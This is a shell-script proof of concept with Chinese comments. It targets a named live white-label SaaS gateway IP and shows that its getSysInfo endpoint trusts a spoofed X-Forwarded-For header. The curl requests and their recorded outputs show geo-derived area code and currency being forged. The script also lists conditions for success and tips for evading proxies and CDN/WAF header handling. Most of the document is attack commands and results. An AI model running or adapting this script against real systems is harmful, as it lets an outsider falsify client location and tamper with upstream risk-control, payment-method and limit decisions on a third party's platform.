# 白标 SaaS 大厅 /hall/api/gohal/getSysInfo：X-Forwarded-For 被采信
#   -> 匿名操纵访客地理派生 recommendAreaCode / recommendCurrency
# 实测目标：153.43.19.211（白标 SaaS 大厅网关，siteCode=1970，currency=CNY）
# 前置：/hall 网关可达 + 头带 Sitecode / Currency；无需 token / Cookie
# 注意：本机有系统代理时必须 --noproxy '*'，否则 200 可能是代理页；建议 HTTP/2

T=https://<hall-or-edge-ip>
S=<siteCode>        # 例 1970
C=<currency>        # 例 CNY

# ---------------------------------------------------------------
# 0) 基线：不注入任何转发头，记录服务端按真实来源 IP 派生的地区/币种
# ---------------------------------------------------------------
curl -sk --noproxy '*' -D b1.hdr -o b1.body \
  "$T/hall/api/gohal/getSysInfo" \
  -H "Sitecode: $S" -H "Currency: $C"
grep -o '"recommend[A-Za-z]*":"[^"]*"' b1.body
# 实测：HTTP 200 / 7985B
#   "recommendCurrency":""
#   "recommendAreaCode":"+65"      # = 平台出口 IP 的落地区

# ---------------------------------------------------------------
# 1) 注入回环地址：服务端拿它当访客 IP 去查地理库 -> 查不到
# ---------------------------------------------------------------
curl -sk --noproxy '*' -o xff_lo.body \
  "$T/hall/api/gohal/getSysInfo" \
  -H "Sitecode: $S" -H "Currency: $C" \
  -H "X-Forwarded-For: 127.0.0.1"
grep -o '"recommendAreaCode":"[^"]*"' xff_lo.body
# 实测：HTTP 200 / 7982B
#   "recommendAreaCode":""         # 基线里的 +65 消失

# ---------------------------------------------------------------
# 2) 注入公网地址：地理库真的按注入值解析 -> 地区/币种一起变
# ---------------------------------------------------------------
curl -sk --noproxy '*' -o xff_in.body \
  "$T/hall/api/gohal/getSysInfo" \
  -H "Sitecode: $S" -H "Currency: $C" \
  -H "X-Forwarded-For: 203.0.113.77"
grep -o '"recommend[A-Za-z]*":"[^"]*"' xff_in.body
# 实测：HTTP 200 / 7987B
#   "recommendCurrency":"USD"
#   "recommendAreaCode":"+1"

# ---------------------------------------------------------------
# 3) 阴性对照：其它转发头不被采信，排除「响应本身随机抖动」
# ---------------------------------------------------------------
curl -sk --noproxy '*' -o ctl.body \
  "$T/hall/api/gohal/getSysInfo" \
  -H "Sitecode: $S" -H "Currency: $C" \
  -H "X-Real-IP: 127.0.0.1" -H "True-Client-IP: 127.0.0.1"
# 实测：HTTP 200 / 7985B，归一化后响应 md5 与基线完全一致
# 归一化 = 先剔除时间戳 / 随机 nonce 等每次都会变的字段，再算摘要

# ---------------------------------------------------------------
# 判定
# ---------------------------------------------------------------
# 成立条件（四条同时满足）：
#   a. 基线 recommendAreaCode 与本机出口 IP 所属地区一致（证明是服务端派生）
#   b. XFF 改变后 recommendAreaCode 跟着变
#   c. XFF 换成同名随机值时结果同样跟着变（不是碰巧）
#   d. X-Real-IP / True-Client-IP 等其它头不产生变化（只有 XFF 被信任）
# 证伪：
#   - 去掉 XFF 仍得到同一组 USD / +1 -> 采信不成立
#   - 该字段后续证明为前端本地计算、服务端不回吐 -> 本条作废
#     （本轮为服务端响应体直接回吐，故成立）
#
# 影响面（实测边界）：
#   - recommendCurrency / recommendAreaCode 是币种推荐、地区风控、
#     支付方式与限额选择的上游输入，可被外部任意伪造
#   - 本轮未观察到据此绕过 siteCode 绑定（9110）或 backstage 402 闸门
#
# 常见失败原因：
#   1) 没加 --noproxy '*'：本地代理返回 200 页面，字节数对不上
#   2) 缺 Sitecode / Currency 头：请求在网关层就被拦（9110 / 402 / 403）
#   3) 目标前置 CDN/WAF 已覆盖或剥离 XFF：此时 XFF 形如「真实IP, 客户端值」，
#      需要看最后一跳是否被采信，或换直连边缘 IP
#   4) 换租户后该字段由前端本地计算：换用下游行为（下单币种/限额）做旁证